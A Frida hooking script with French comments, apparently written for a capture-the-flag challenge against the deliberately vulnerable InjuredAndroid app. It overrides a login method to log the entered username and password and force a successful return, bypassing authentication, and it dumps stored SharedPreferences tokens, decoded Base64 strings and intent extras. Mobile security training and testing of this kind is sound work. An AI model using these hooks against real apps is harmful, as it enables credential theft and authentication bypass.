/**
 * hook_login.js
 * ─────────────────────────────────────────────────────────────
 * Hook du mécanisme d'authentification de FlagEightLogInActivity.
 *
 * Objectif :
 *   1. Intercepter la méthode de vérification du login/password.
 *   2. Loguer les credentials saisis.
 *   3. Forcer un retour positif pour bypasser l'auth.
 *
 * Usage :
 *   frida -U -l hook_login.js -f b3nac.injuredandroid --no-pause
 * ─────────────────────────────────────────────────────────────
 */

Java.perform(function () {

    /* ── 1. Hook de FlagEightLogInActivity ─────────────────── */
    var FlagEight = Java.use('b3nac.injuredandroid.FlagEightLogInActivity');

    // Méthode de login (adapter le nom exact selon la décompilation jadx)
    try {
        FlagEight.login.overload('java.lang.String', 'java.lang.String')
            .implementation = function (user, pass) {
                console.log('\n[*] login() appelé');
                console.log('[*] Username : ' + user);
                console.log('[*] Password : ' + pass);
                // Forcer le retour true
                return true;
            };
        console.log('[+] Hook FlagEightLogInActivity.login(String,String) en place');
    } catch (e) {
        console.log('[!] Surcharge (String,String) non trouvée : ' + e);
    }

    /* ── 2. Hook de SharedPreferences ───────────────────────
       Capturer les accès aux préférences (tokens stockés)         */
    var SharedPreferences = Java.use('android.app.SharedPreferencesImpl');
    SharedPreferences.getString.overload('java.lang.String', 'java.lang.String')
        .implementation = function (key, defValue) {
            var value = this.getString(key, defValue);
            if (value !== null && value.length > 0) {
                console.log('[*] SharedPreferences.getString("' + key + '") → ' + value);
            }
            return value;
        };
    console.log('[+] Hook SharedPreferences.getString en place');

    /* ── 3. Hook de Base64.decode (pour tokens encodés) ─────── */
    var Base64 = Java.use('android.util.Base64');
    Base64.decode.overload('[B', 'int').implementation = function (input, flags) {
        var decoded = this.decode(input, flags);
        var str = Java.use('java.lang.String').$new(decoded, 'UTF-8');
        if (str.length() > 0 && str.length() < 200) {
            console.log('[*] Base64.decode → "' + str + '"');
        }
        return decoded;
    };
    console.log('[+] Hook Base64.decode en place');

    /* ── 4. Dump de tous les Intent extras au démarrage ─────── */
    var Activity = Java.use('android.app.Activity');
    Activity.onCreate.overload('android.os.Bundle').implementation = function (bundle) {
        var intent = this.getIntent();
        if (intent !== null) {
            var extras = intent.getExtras();
            if (extras !== null) {
                var keys = extras.keySet().toArray();
                for (var i = 0; i < keys.length; i++) {
                    console.log('[*] Intent extra: ' + keys[i] + ' = ' + extras.get(keys[i]));
                }
            }
        }
        this.onCreate(bundle);
    };
    console.log('[+] Hook Activity.onCreate (Intent dump) en place');

});
